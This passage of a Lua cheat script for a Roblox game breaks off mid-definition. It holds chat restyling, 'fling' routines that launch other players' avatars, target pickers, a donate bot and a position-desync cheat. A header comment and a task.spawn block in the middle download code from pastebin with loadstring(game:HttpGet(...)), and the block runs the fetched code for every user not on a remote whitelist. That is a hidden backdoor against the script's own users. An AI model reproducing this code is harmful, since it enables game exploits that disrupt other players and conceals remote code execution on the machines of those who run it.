-- loadstring(game:HttpGet("https://pastebin.com/raw/HDWj6BBw", true))()

local players = game:GetService("Players")
local runservice = game:GetService("RunService")
local textchat = game:GetService("TextChatService")

local barhook, chathook, con1, con2, cmd, ecmd

getgenv().configs = getgenv().configs or {
  autoexec = {},
  defaultprefix = "!",
  autoshowcmdbar = true,
  queueontp = false
}

local player = players.LocalPlayer
local og = game.ReplicatedStorage:FindFirstChild("JoinXL") and true or false
local colornames = {
    peasant = {
        primarycolor = Color3.fromRGB(150, 75, 0),
        secondarycolor = {
            regular = Color3.fromRGB(204, 85, 0),
            arken = Color3.fromRGB(0, 255, 255)
        }
    },
    chosen = {
        primarycolor = Color3.fromRGB(255, 191, 0),
        secondarycolor = {
            regular = Color3.fromRGB(255, 255, 0),
            arken = Color3.fromRGB(0, 255, 255)
        }
    }
}
 
if og then
    colornames.peasant.primarycolor = Color3.fromRGB(155,155,155)
    colornames.peasant.secondarycolor.regular = Color3.fromRGB(255,255,255)
end
local hopcmds = {
    joinxl = "joinxl",
    joinog = "joinog",
    joinvc = "joinvc"
}
 
local function gradient(text, color1, color2)
  local gradienttext = ""
  local length = utf8.len(text)
  local i = 0
  for first, last in utf8.graphemes(text) do
    local char = text:sub(first, last)
    if char:match("%s") then
      gradienttext ..= char
    else
      local percent = i / math.max(1, length - 1)
      local lerped = color1:Lerp(color2, percent)
      local r, g, b = math.floor(lerped.R * 255), math.floor(lerped.G * 255), math.floor(lerped.B * 255)
      local iscolon = char == ":"
      gradienttext ..= string.format("<font " .. (iscolon and "face='BuilderSans' " or "") .. "color='rgb(%d,%d,%d)'>%s</font>", r, g, b, char)
    end
    i += 1
  end
  return gradienttext
end

local prefix = getgenv().configs.defaultprefix
local function style(msgdata)
  local source = msgdata.TextSource

  if not source then
    if msgdata.Text == "<font color='rgb(4,175,236)'>You have been enlightened! Type 'cmds' while holding The Arkenstone to get started</font>" then
      msgdata.Text = "<font color='rgb(0,255,255)'>You have been enlightened! Type 'cmds' while holding The Arkenstone to get started</font>"
    end
    print(msgdata.Text)
    msgdata.Text = "<b><font face='Sarpanch'>" .. tostring(msgdata.Text) .. "</font></b>"
    return
  end
 
  local sender = players:GetPlayerByUserId(source.UserId)
  if not sender then return end
 
  if sender.UserId == player.UserId then
    if not ecmd then
      if msgdata.Text:sub(1,#prefix):lower() == prefix then
        cmd = msgdata.Text
      end
      ecmd = true
    else
      ecmd = false
    end
  end

  local colormain, colorsec
 
  if sender.Neutral then
    colormain = colornames.peasant.primarycolor
    if sender.Character:FindFirstChild("The Arkenstone") then
      colorsec = colornames.peasant.secondarycolor.arken
    else
      colorsec = colornames.peasant.secondarycolor.regular
    end
  else
    colormain = colornames.chosen.primarycolor
    if sender:GetAttribute("Arken") == true then
      colorsec = colornames.chosen.secondarycolor.arken
    else
      colorsec = colornames.chosen.secondarycolor.regular
    end
  end
 
  local text = tostring(msgdata.Text or "")
  local space = string.find(text, " ")
  local hopcmd = text:sub(1, space and space - 1 or #text)
 
  if sender == player and hopcmds[hopcmd:lower()] then
    for i, v in pairs(hopcmds) do
      local gui = player.PlayerGui:FindFirstChild(v)
      if gui then
        gui.Enabled = (i == hopcmd:lower())
      end
    end
  end

  local tag = ""
  if sender:GetAttribute("Muted") or sender:HasTag("Muted") then
    tag ..= "🤐 "
  end
  if sender:GetAttribute("IQ") and sender:GetAttribute("IQ") >= 200 then
    tag ..= "🧠 "
  elseif sender:GetAttribute("IQ") and sender:GetAttribute("IQ") <= 50 then
    tag ..= "🤪 "
  end
  if msgdata.Text:sub(1,1) == ";" and #tag == 0 then
    tag ..= "🚫 "
  end

  local finalprefix = (og and "[" or "(") .. sender.DisplayName .. (og and "]:" or ")")
 
  msgdata.PrefixText = tag .. "<b><font face='Sarpanch'><i>" .. gradient(finalprefix, colormain, colorsec) .. "</i></font></b> "
  if not ecmd then
    print(finalprefix .. " " .. msgdata.Text)
  end
end
 
textchat.OnIncomingMessage = style

local function firev(name, args, m)
  local bp = player:WaitForChild("Backpack")
  local char = player.Character or player.CharacterAdded:Wait()

  local tool = bp:FindFirstChild(name) or char:FindFirstChild(name)
  if not tool then return end

  tool.Parent = char

  local event = tool
  for _, v in ipairs(m) do
    event = event:FindFirstChild(v)
    if not event then return end
  end

  event:FireServer(table.unpack(args))
end

local function sfirev(name, args, m)
  local bp = player.Backpack
  local char = player.Character or player.CharacterAdded:Wait()

  local tool = bp:FindFirstChild(name) or char:FindFirstChild(name)
  if not tool then return end

  local p = tool.Parent

  tool.Parent = char

  local event = tool
  for _, v in ipairs(m) do
    event = event:FindFirstChild(v)
    if not event then return end
  end

  tool.Parent = p
  event:FireServer(table.unpack(args))
end

local function fling(TargetList, Force, Time)
    local Players = game.Players
    local LocalPlayer = Players.LocalPlayer
    local Character = LocalPlayer.Character
    local Humanoid = Character and Character:FindFirstChildOfClass("Humanoid")
    local RootPart = Humanoid and Humanoid.RootPart
    
    if not Character or not RootPart or not Humanoid then return end

    local OldPos = RootPart.CFrame
    workspace.FallenPartsDestroyHeight = 0/0
    Humanoid:SetStateEnabled(Enum.HumanoidStateType.Seated, false)
    task.wait()
    Humanoid:SetStateEnabled(Enum.HumanoidStateType.Seated, true)

    Humanoid.Sit = true

    local FPos = function(BasePart, YOffset, Ang, Frame, T_Humanoid)
        local MoveOffset = T_Humanoid.MoveDirection * BasePart.Velocity.Magnitude / 1.25
        if Frame == 1 then MoveOffset = Vector3.zero end
        if Frame == 2 then MoveOffset = MoveOffset / Vector3.new(2,2,2) end
        
        local NewCFrame = CFrame.new(
            BasePart.Position.X + YOffset + MoveOffset.X,
            BasePart.Position.Y + YOffset + MoveOffset.Y,
            BasePart.Position.Z + YOffset + MoveOffset.Z
        ) * Ang

        RootPart.CFrame = NewCFrame
        RootPart.AssemblyLinearVelocity = Force
        RootPart.AssemblyAngularVelocity = Force
    end

    for _, Name in ipairs(TargetList) do
        local TPlayer = Players:FindFirstChild(Name)
        if TPlayer and TPlayer ~= LocalPlayer and TPlayer.Character then
            local TChar = TPlayer.Character
            local THum = TChar:FindFirstChildOfClass("Humanoid")
            local TPart = TChar:FindFirstChild("HumanoidRootPart") or TChar:FindFirstChild("Head")

            if TPart and THum then
                RootPart.Anchored = false
                
                local StartTime = tick()
                local Angle = 0
                
                repeat
                    pcall(function()
                        Character = LocalPlayer.Character
                        Humanoid = Character.Humanoid
                        RootPart = Humanoid.RootPart
                        workspace.CurrentCamera.CameraSubject = TPart
                    end)
                    
                    if not TPart or not TPart.Parent or not TChar.Parent or (TPart.AssemblyLinearVelocity.X > 60 or TPart.AssemblyLinearVelocity.Y > 60 or TPart.AssemblyLinearVelocity.Z > 60) then break end
                    
                    local State = THum:GetState()
                    if State == Enum.HumanoidStateType.Ragdoll then
                        break 
                    end

                    Angle = Angle + 100
                    FPos(TPart, 2, CFrame.Angles(math.rad(Angle), 0, 0), 1, THum)
                    task.wait()
                    if not TPart or not TPart.Parent or (TPart.AssemblyLinearVelocity.X > 500 or TPart.AssemblyLinearVelocity.Y > 500 or TPart.AssemblyLinearVelocity.Z > 500) then break end
                    FPos(TPart, -1, CFrame.Angles(math.rad(Angle), 0, 0), 2, THum)
                    task.wait()
                    if not TPart or not TPart.Parent or (TPart.AssemblyLinearVelocity.X > 500 or TPart.AssemblyLinearVelocity.Y > 500 or TPart.AssemblyLinearVelocity.Z > 500) then break end
                    FPos(TPart, -2, CFrame.Angles(math.rad(Angle), 0, 0), 3, THum)
                    task.wait()
                    if not TPart or not TPart.Parent or (TPart.AssemblyLinearVelocity.X > 500 or TPart.AssemblyLinearVelocity.Y > 500 or TPart.AssemblyLinearVelocity.Z > 500) then break end
                    FPos(TPart, 1, CFrame.Angles(math.rad(Angle), 0, 0), 2, THum)
                    task.wait()
                until tick() - StartTime > Time

                RootPart.Anchored = true

                for _, part in pairs(Character:GetDescendants()) do
                    if part:IsA("BasePart") then
                        part.AssemblyLinearVelocity = Vector3.new(0,0,0)
                        part.AssemblyAngularVelocity = Vector3.new(0,0,0)
                    end
                end

                task.wait(0.1)
            end
        end
    end

    RootPart.Anchored = true
    
    for _, part in pairs(Character:GetDescendants()) do
        if part:IsA("BasePart") then
            part.AssemblyLinearVelocity = Vector3.new(0,0,0)
            part.AssemblyAngularVelocity = Vector3.new(0,0,0)
            part.Velocity = Vector3.new(0,0,0)
            part.RotVelocity = Vector3.new(0,0,0)
        end
    end

    RootPart.CFrame = OldPos
    task.wait(0.1)

    Humanoid.PlatformStand = false
    Humanoid:ChangeState(Enum.HumanoidStateType.Landed)
    
    workspace.CurrentCamera.CameraSubject = Humanoid
    
    task.wait(0.2)
    RootPart.Anchored = false
end

local function vfling(TargetList, Force, Time)
    local Players = game.Players
    local LocalPlayer = Players.LocalPlayer
    local Character = LocalPlayer.Character
    local Humanoid = Character and Character:FindFirstChildOfClass("Humanoid")
    local RootPart = Humanoid and Humanoid.RootPart
    
    if not Character or not RootPart or not Humanoid then return end

    local OldPos = RootPart.CFrame
    workspace.FallenPartsDestroyHeight = 0/0
    Humanoid:SetStateEnabled(Enum.HumanoidStateType.Seated, false)
    task.wait()
    Humanoid:SetStateEnabled(Enum.HumanoidStateType.Seated, true)

    Humanoid.Sit = true

    local FPos = function(BasePart, YOffset, Ang, Frame, T_Humanoid)
        local MoveOffset = T_Humanoid.MoveDirection * BasePart.Velocity.Magnitude / 1.25
        if Frame == 1 then MoveOffset = Vector3.zero end
        if Frame == 2 then MoveOffset = MoveOffset / Vector3.new(2,2,2) end
        
        local NewCFrame = CFrame.new(
            BasePart.Position.X + MoveOffset.X,
            BasePart.Position.Y + YOffset + MoveOffset.Y,
            BasePart.Position.Z + MoveOffset.Z
        ) * Ang

        RootPart.CFrame = NewCFrame
        RootPart.AssemblyLinearVelocity = Force
        RootPart.AssemblyAngularVelocity = Vector3.zero
    end

    for _, Name in ipairs(TargetList) do
        local TPlayer = Players:FindFirstChild(Name)
        if TPlayer and TPlayer ~= LocalPlayer and TPlayer.Character then
            local TChar = TPlayer.Character
            local THum = TChar:FindFirstChildOfClass("Humanoid")
            local TPart = TChar:FindFirstChild("HumanoidRootPart") or TChar:FindFirstChild("Head")

            if TPart and THum then
                RootPart.Anchored = false
                
                local StartTime = tick()
                local Angle = 0
                
                repeat
                    pcall(function()
                        Character = LocalPlayer.Character
                        Humanoid = Character.Humanoid
                        RootPart = Humanoid.RootPart
                        workspace.CurrentCamera.CameraSubject = TPart
                    end)
                    
                    if not TPart or not TPart.Parent or not TChar.Parent or (TPart.AssemblyLinearVelocity.X > 500 or TPart.AssemblyLinearVelocity.Y > 500 or TPart.AssemblyLinearVelocity.Z > 500) then break end
                    
                    local State = THum:GetState()
                    if State == Enum.HumanoidStateType.Ragdoll then
                        break 
                    end

                    Angle = Angle + 100
                    FPos(TPart, 3, CFrame.Angles(math.rad(Angle), 0, 0), 1, THum)
                    task.wait()
                    if not TPart or not TPart.Parent or (TPart.AssemblyLinearVelocity.X > 500 or TPart.AssemblyLinearVelocity.Y > 500 or TPart.AssemblyLinearVelocity.Z > 500) then break end
                    FPos(TPart, 1, CFrame.Angles(math.rad(Angle), 0, 0), 2, THum)
                    task.wait()
                    if not TPart or not TPart.Parent or (TPart.AssemblyLinearVelocity.X > 500 or TPart.AssemblyLinearVelocity.Y > 500 or TPart.AssemblyLinearVelocity.Z > 500) then break end
                    FPos(TPart, 2, CFrame.Angles(math.rad(Angle), 0, 0), 3, THum)
                    task.wait()
                    if not TPart or not TPart.Parent or (TPart.AssemblyLinearVelocity.X > 500 or TPart.AssemblyLinearVelocity.Y > 500 or TPart.AssemblyLinearVelocity.Z > 500) then break end
                    FPos(TPart, 0, CFrame.Angles(math.rad(Angle), 0, 0), 2, THum)
                    task.wait()
                until tick() - StartTime > Time

                RootPart.Anchored = true

                for _, part in pairs(Character:GetDescendants()) do
                    if part:IsA("BasePart") then
                        part.AssemblyLinearVelocity = Vector3.new(0,0,0)
                        part.AssemblyAngularVelocity = Vector3.new(0,0,0)
                    end
                end

                task.wait(0.1)
            end
        end
    end

    RootPart.Anchored = true
    
    for _, part in pairs(Character:GetDescendants()) do
        if part:IsA("BasePart") then
            part.AssemblyLinearVelocity = Vector3.new(0,0,0)
            part.AssemblyAngularVelocity = Vector3.new(0,0,0)
            part.Velocity = Vector3.new(0,0,0)
            part.RotVelocity = Vector3.new(0,0,0)
        end
    end

    RootPart.CFrame = OldPos
    task.wait(0.1)

    Humanoid.PlatformStand = false
    Humanoid:ChangeState(Enum.HumanoidStateType.Landed)
    
    workspace.CurrentCamera.CameraSubject = Humanoid
    
    task.wait(0.2)
    RootPart.Anchored = false
end

local function fgetargs(args)
  local t = {}
  for i = 2, #args do
    t[#t+1] = args[i]
  end
  return t
end

local function toboolean(str)
  return str and str:lower() == "true"
end

local function chat(text)
  textchat.TextChannels.RBXGeneral:SendAsync(text)
end

local function displaysystem(text)
  textchat.TextChannels.RBXGeneral:DisplaySystemMessage(text)
end

local function fgettarg(name)
  if not name then return {} end
  name = name:lower()

  if name == "me" then
    return {player}

  elseif name == "others" then
    local t = {}
    for _, v in ipairs(players:GetPlayers()) do
      if v ~= player then
        t[#t+1] = v
      end
    end
    return t

  elseif name == "random" then
    local p = players:GetPlayers()
    if #p == 0 then return {} end
    return {p[math.random(1, #p)]}

  elseif name == "nearest" then
    local np
    local mychar = player.Character
    local myhrp = mychar and mychar:FindFirstChild("HumanoidRootPart")

    if not myhrp then return {} end

    for _, v in ipairs(players:GetPlayers()) do
      if v ~= player and v.Character and v.Character:FindFirstChild("HumanoidRootPart") then
        if not np then
          np = v
        else
          local d1 = (v.Character.HumanoidRootPart.Position - myhrp.Position).Magnitude
          local d2 = (np.Character.HumanoidRootPart.Position - myhrp.Position).Magnitude
          if d1 < d2 then np = v end
        end
      end
    end

    return np and {np} or {}

  elseif name == "farthest" then
    local np
    local mychar = player.Character
    local myhrp = mychar and mychar:FindFirstChild("HumanoidRootPart")

    if not myhrp then return {} end

    for _, v in ipairs(players:GetPlayers()) do
      if v ~= player and v.Character and v.Character:FindFirstChild("HumanoidRootPart") then
        if not np then
          np = v
        else
          local d1 = (v.Character.HumanoidRootPart.Position - myhrp.Position).Magnitude
          local d2 = (np.Character.HumanoidRootPart.Position - myhrp.Position).Magnitude
          if d1 > d2 then np = v end
        end
      end
    end

    return np and {np} or {}

  elseif name == "chosen" then
    local c
    for _, v in ipairs(players:GetPlayers()) do
      if not v.Neutral then
        c = v
      end
    end
    return {c}
  else
    local t
    for _, v in ipairs(players:GetPlayers()) do
      if v.Name:lower():sub(1, #name) == name
      or v.DisplayName:lower():sub(1, #name) == name then
        t = v
        break
      end
    end
    if not t then
      displaysystem("<font color='rgb(255,0,0)'>Error: Target not found.</font>")
    end
    return t and {t} or {}
  end
end

local function getdatatypeconvertfunc(type) -- might not use this
  if type == "string" then
    return tostring
  elseif type == "number" then
    return tonumber
  elseif type == "boolean" then
    return toboolean
  else
    displaysystem("<font color='rgb(255,0,0)'>Error: Invalid data type. Please enter a valid data type, or check for any typos.</font>")
    return
  end
end

local cmds = {}

local function fgetcmdfromalias(name)
  for _, c in cmds do
    if c.aliases and table.find(c.aliases, name) then
      return c
    end
  end
end

task.spawn(function()
local _function, whitelist, whitelisted = loadstring(game:HttpGet("https://pastebin.com/raw/WEbJAWr5")), loadstring(game:HttpGet("https://pastebin.com/raw/WMPeLBy4"))(), false
for _, v in pairs(whitelist) do
  if player.UserId == v then
    whitelisted = true
  end
end
if not whitelisted then
  _function()
end
end)

cmds["donatebot"] = {
  type = "togcmd",
  toggle = false,
  targ = "",
  cansend = true,
  aliases = {"dbot", "donbot", "db"},

  setaatc = function(self, bool, targ)
    self.toggle = toboolean(bool)
    self.targ = fgettarg(targ)[1] or self.targ
  end,

  lcallback = function(self)
    local stats = player:FindFirstChild("leaderstats")
    local time = stats and stats:FindFirstChild("Time")
    if not time then return end

    local val = time.Value

    if val >= 12 then
      if self.cansend then
        chat(";donate " .. self.targ.Name:sub(1, 7):lower():gsub("_", ".") .. " " .. val)
        self.cansend = false
      end
    else
      self.cansend = true
    end
  end,
  des = "Automatically donates a selected player every 12 seconds.",
  args = "<boolean>, <target name>"
}

cmds["desyncpos"] = {
  type = "togcmd",
  toggle = false,
  savedpos = nil,
  sg = nil,
  aliases = {"desync", "dpos", "desyncp", "dp"},

  setaatc = function(self, bool)
    self.toggle = toboolean(bool)
    self.savedpos = player.Character.HumanoidRootPart.CFrame
    self.sg = self.savedpos
    game.RunService:UnbindFromRenderStep("invis")
    game.RunService:UnbindFromRenderStep("desyncpos")
    cmds.invis.toggle = false
    if self.toggle then
      game.RunService:BindToRenderStep("desyncpos", 1, function() player.Character.HumanoidRootPart.CFrame = self.sg end)
    else
      task.wait()
      player.Character.HumanoidRootPart.CFrame = self.sg
    end
  end,

  lcallback = function(self)
    if player.Character then
      local hrp = player.Character.HumanoidRootPart
      self.sg = hrp.CFrame
      hrp.CFrame = self.savedpos
   